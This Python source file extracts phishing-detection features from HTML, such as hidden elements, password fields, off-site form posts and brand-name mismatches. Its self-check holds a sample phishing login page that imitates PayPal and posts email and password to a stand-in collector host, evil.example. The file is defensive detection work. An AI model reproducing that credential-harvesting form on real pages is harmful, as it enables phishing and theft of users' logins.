"""Page Guard features from static HTML.

Two steps, both mirrored in JavaScript; keep them in step (parity test: page_guard/parity.mjs):
  raw(html, url)       what the page shows  ↔ js/page_guard_extract.js, run in the page after load
  summarize(raw, ...)  domains, DOM text, hand-made features ↔ summarize() in js/page_guard.ts

Hidden means: the hidden attribute, aria-hidden="true", an inline style with display:none or
visibility:hidden, or <input type=hidden>. Computed CSS is not used, so a live DOM and stored HTML
give the same answer.
"""
import functools
import ipaddress
import json
import math
import re
from pathlib import Path
from urllib.parse import urljoin, urlsplit

import lxml.etree
import lxml.html
import tldextract

TEXT_CHARS = 2500   # visible text kept (more than 512 tokens' worth)
MAX_HTML = 3_000_000
MAX_HOSTS = 200
SKIP = {"script", "style", "noscript", "template", "svg", "math", "head", "iframe", "object", "embed", "canvas", "video", "audio"}
FIELD_TAGS = {"input", "textarea", "select"}
NO_FIELD = {"hidden", "submit", "button", "image", "reset", "checkbox", "radio"}
HIDDEN_STYLE = re.compile(r"display\s*:\s*none|visibility\s*:\s*hidden", re.I)
WS = re.compile(r"\s+")
NON_WORD = re.compile(r"[^0-9a-z]+")
BRANDS = {k: set(v) for k, v in json.loads((Path(__file__).resolve().parent.parent / "js/page_guard_brands.json").read_text()).items() if not k.startswith("_")}
BRAND_RE = {k: re.compile(r"(?<![0-9a-z])" + re.escape(k) + r"(?![0-9a-z])") for k in BRANDS}
FEATURES = ["pw_no_history", "offsite_post", "brand_mismatch", "ext_link_ratio", "null_link_ratio",
            "log_links", "log_text", "ip_host", "log_fields"]
_TLD = tldextract.TLDExtract(suffix_list_urls=(), cache_dir=None)  # bundled public suffix list, no network


def _hidden(el) -> bool:
    a = el.attrib
    return ("hidden" in a or a.get("aria-hidden", "").strip().lower() == "true"
            or bool(HIDDEN_STYLE.search(a.get("style", "")))
            or (el.tag == "input" and a.get("type", "").strip().lower() == "hidden"))


def _label(el) -> str:
    for k in ("placeholder", "aria-label", "name", "id", "autocomplete"):
        v = NON_WORD.sub(" ", el.get(k, "").lower()).strip()
        if v:
            return v[:24].strip()
    return ""


def norm_url(url: str) -> str:
    """The URL as location.href shows it, for the parts that matter here: lower-case punycode host."""
    try:
        p = urlsplit(url)
        h = p.hostname
    except ValueError:
        return url
    if not h:
        return url
    netloc = p.netloc.rsplit("@", 1)
    netloc[-1] = netloc[-1].lower().replace(h, _idna(h), 1)
    return p._replace(netloc="@".join(netloc)).geturl()


def raw(html: str, url: str) -> dict:
    """The fields extract.js returns for a loaded page."""
    url = norm_url(url)
    out = {"url": url, "title": "", "text": "", "text_len": 0, "fields": [], "actions": [], "hosts": {}, "null_links": 0}
    try:
        doc = lxml.html.document_fromstring(html[:MAX_HTML])
    except (ValueError, lxml.etree.ParserError):
        return out
    t = doc.find(".//title")
    out["title"] = WS.sub(" ", t.text_content()).strip()[:200] if t is not None else ""
    parts = []

    def walk(el):
        if not isinstance(el.tag, str) or _hidden(el):
            return
        tag = el.tag.lower()
        if tag in FIELD_TAGS:
            typ = el.get("type", "text").strip().lower() or "text" if tag == "input" else tag
            if typ not in NO_FIELD:
                out["fields"].append([typ, _label(el)])
            return
        if tag in SKIP:
            return
        if tag == "form":
            out["actions"].append(el.get("action", "").strip())
        elif tag == "a" and el.get("href") is not None:
            link(el.get("href").strip())
        if el.text:
            parts.append(el.text)
        for c in el:
            walk(c)
            if c.tail:
                parts.append(c.tail)

    def link(href):
        low = href.lower()
        if not href or href.startswith("#") or low.startswith("javascript:"):
            out["null_links"] += 1
            return
        if low.startswith(("mailto:", "tel:", "data:", "sms:")):
            return
        try:
            host = _host(urljoin(url, href))
        except ValueError:  # like new URL() throwing in extract.js: the link is skipped
            return
        if host and (host in out["hosts"] or len(out["hosts"]) < MAX_HOSTS):
            out["hosts"][host] = out["hosts"].get(host, 0) + 1

    walk(doc)
    text = WS.sub(" ", " ".join(parts)).strip()
    out["text"], out["text_len"] = text[:TEXT_CHARS], len(text)
    return out


def _host(url: str) -> str:
    """Lower-case ASCII (punycode) host, as the browser's URL.hostname gives it."""
    try:
        h = urlsplit(url).hostname or ""
    except ValueError:
        return ""
    return _idna(h)


def _idna(h: str) -> str:
    try:
        return h if h.isascii() else h.encode("idna").decode()
    except UnicodeError:
        return h


@functools.lru_cache(maxsize=500_000)
def domain(host: str) -> str:
    """Registrable domain (eTLD+1, ICANN suffixes only, as tldts getDomain); the host itself for IPs."""
    if not host:
        return ""
    host = _idna(host)
    try:
        ipaddress.ip_address(host.strip("[]"))
        return host
    except ValueError:
        pass
    e = _TLD(host)
    if e.suffix:
        return e.top_domain_under_public_suffix or host
    return ".".join(host.split(".")[-2:])  # unknown TLD: the PSL default rule "*", as tldts does


def _action_domain(action: str, url: str, page_dom: str) -> str:
    low = action.lower()
    if not action or action.startswith("#"):
        return "same"
    if low.startswith("javascript:"):
        return "js"
    if low.startswith("mailto:"):
        return "mailto"
    try:
        d = domain(_host(urljoin(url, action)))
    except ValueError:  # like new URL() throwing in page_guard.ts: counted as "same"
        d = ""
    return "same" if not d or d == page_dom else d


def brand_mismatch(title: str, text: str, page_dom: str) -> int:
    hay = f"{title} {text[:300]}".lower()
    label = page_dom.split(".")[0]
    for k, own in BRANDS.items():
        if BRAND_RE[k].search(hay) and page_dom not in own and label != k.replace(" ", ""):
            return 1
    return 0


def summarize(r: dict, history: bool = False) -> dict:
    """DOM text halves and hand-made features. history: the user has visited this site before
    (always False in training, so at runtime it can only lower the score)."""
    page_dom = domain(_host(r["url"]))
    ext, same = {}, 0
    for h, n in r["hosts"].items():
        d = domain(h)
        if d == page_dom:
            same += n
        else:
            ext[d] = ext.get(d, 0) + n
    n_ext, n_null = sum(ext.values()), r["null_links"]
    total = same + n_ext + n_null
    top = [d for d, _ in sorted(ext.items(), key=lambda kv: (-kv[1], kv[0]))[:3]]
    actions = list(dict.fromkeys(_action_domain(a, r["url"], page_dom) for a in r["actions"]))
    fields = [f"{t}:{l}" if l else t for t, l in r["fields"]]
    has_pw = any(t == "password" for t, _ in r["fields"])
    head = (f"[TITLE] {r['title'][:120]} [FORMS] {' '.join(fields[:12]) or 'none'} [ACTIONS] {' '.join(actions[:5]) or 'none'}"
            f" [LINKS] same {same} ext {n_ext} null {n_null}{''.join(' ' + d for d in top)}")
    try:
        ip = int(bool(ipaddress.ip_address(_host(r["url"]).strip("[]"))))
    except ValueError:
        ip = 0
    feats = {
        "pw_no_history": int(has_pw and not history),
        "offsite_post": int(any(a not in ("same", "js") for a in actions)),
        "brand_mismatch": brand_mismatch(r["title"], r["text"], page_dom),
        "ext_link_ratio": n_ext / total if total else 0.0,
        "null_link_ratio": n_null / total if total else 0.0,
        "log_links": math.log1p(total) / 6,
        "log_text": math.log1p(r["text_len"]) / 9,
        "ip_host": ip,
        "log_fields": math.log1p(len(fields)) / 3,
    }
    return {"domain": page_dom, "dom_head": head, "dom_text": " [TEXT] " + r["text"], "features": [round(feats[k], 5) for k in FEATURES]}


if __name__ == "__main__":  # self-check on a tiny phishing-shaped page
    page = """<html><head><title>PayPal: Log in</title></head><body>
    <div style="display:none">secret</div><p hidden>also hidden</p>
    <form action="https://collect.evil.example/p.php"><input type="email" placeholder="Email">
    <input type="password" name="pass"><input type="hidden" name="t" value="1"><button>Log In</button></form>
    <a href="#">Forgot?</a> <a href="https://www.paypal.com/help">Help</a> <a href="/x">x</a></body></html>"""
    r = raw(page, "https://paypal-secure.login.example.net/signin")
    assert r["title"] == "PayPal: Log in" and "secret" not in r["text"] and "hidden" not in r["text"], r
    assert r["fields"] == [["email", "email"], ["password", "pass"]], r["fields"]
    s = summarize(r)
    f = dict(zip(FEATURES, s["features"]))
    assert f["pw_no_history"] == 1 and f["offsite_post"] == 1 and f["brand_mismatch"] == 1, f
    assert summarize(r, history=True)["features"][0] == 0
    assert "evil.example" in s["dom_head"] and "paypal.com" in s["dom_head"], s
    assert _action_domain("https://[bad/x", "https://a.example/", "a.example") == "same"
    assert norm_url("https://Bücher.Example:8443/Ü?x=1") == "https://xn--bcher-kva.example:8443/Ü?x=1"
    assert brand_mismatch("PayPal", "", "paypal.com") == 0 and domain("collect.evil.example") == "evil.example"
    print(s["dom_head"], "\nok")
